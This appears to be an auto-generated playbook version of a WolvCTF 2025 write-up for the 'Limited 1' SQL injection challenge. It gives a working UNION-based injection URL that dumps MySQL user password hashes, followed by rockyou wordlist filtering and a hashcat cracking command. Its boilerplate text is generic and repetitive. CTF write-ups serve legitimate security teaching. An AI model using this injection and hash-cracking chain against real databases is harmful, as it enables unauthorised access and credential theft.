# Limited 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-46C2A2791312343D`
> Repository: WolvSec/WolvCTF-2025-Challenges-Public
> Original path: web/limited/solution/solve.md
> Source: https://github.com/WolvSec/WolvCTF-2025-Challenges-Public/blob/3dcf56bfae15d1f8abc73174dbcade8e4ad0361b/web/limited/solution/solve.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** WolvCTF 2025 Challenges Public
**Difficulty:** 

## Description

Public wolvctf 2025 challenges public write-up for Limited 1.

## Concept

Public wolvctf 2025 challenges public write-up for Limited 1.

## Objective

Reproduce the documented solution for Limited 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, hashcat, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
http://localhost:40000/query?price=10.99&price_op=%3E/*&limit=*/100%20union%20SELECT%20User,%20CONCAT(%27$mysql%27,LEFT(authentication_string,6),%27*%27,INSERT(HEX(SUBSTR(authentication_string,8)),41,0,%27*%27))%20AS%20hash,%20plugin,4%20FROM%20mysql.user

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
$mysql$A$005**<some-hex-digits)

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
awk 'length($0) == 13' rockyou.txt > rockyou13.txt
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
hashcat -m 7401 -a 0 -O ./hashes.txt rockyou13.txt
```

## Source

- Repository: `WolvSec/WolvCTF-2025-Challenges-Public`
- Path: `web/limited/solution/solve.md`
- Commit: `3dcf56bfae15d1f8abc73174dbcade8e4ad0361b`
- URL: https://github.com/WolvSec/WolvCTF-2025-Challenges-Public/blob/3dcf56bfae15d1f8abc73174dbcade8e4ad0361b/web/limited/solution/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
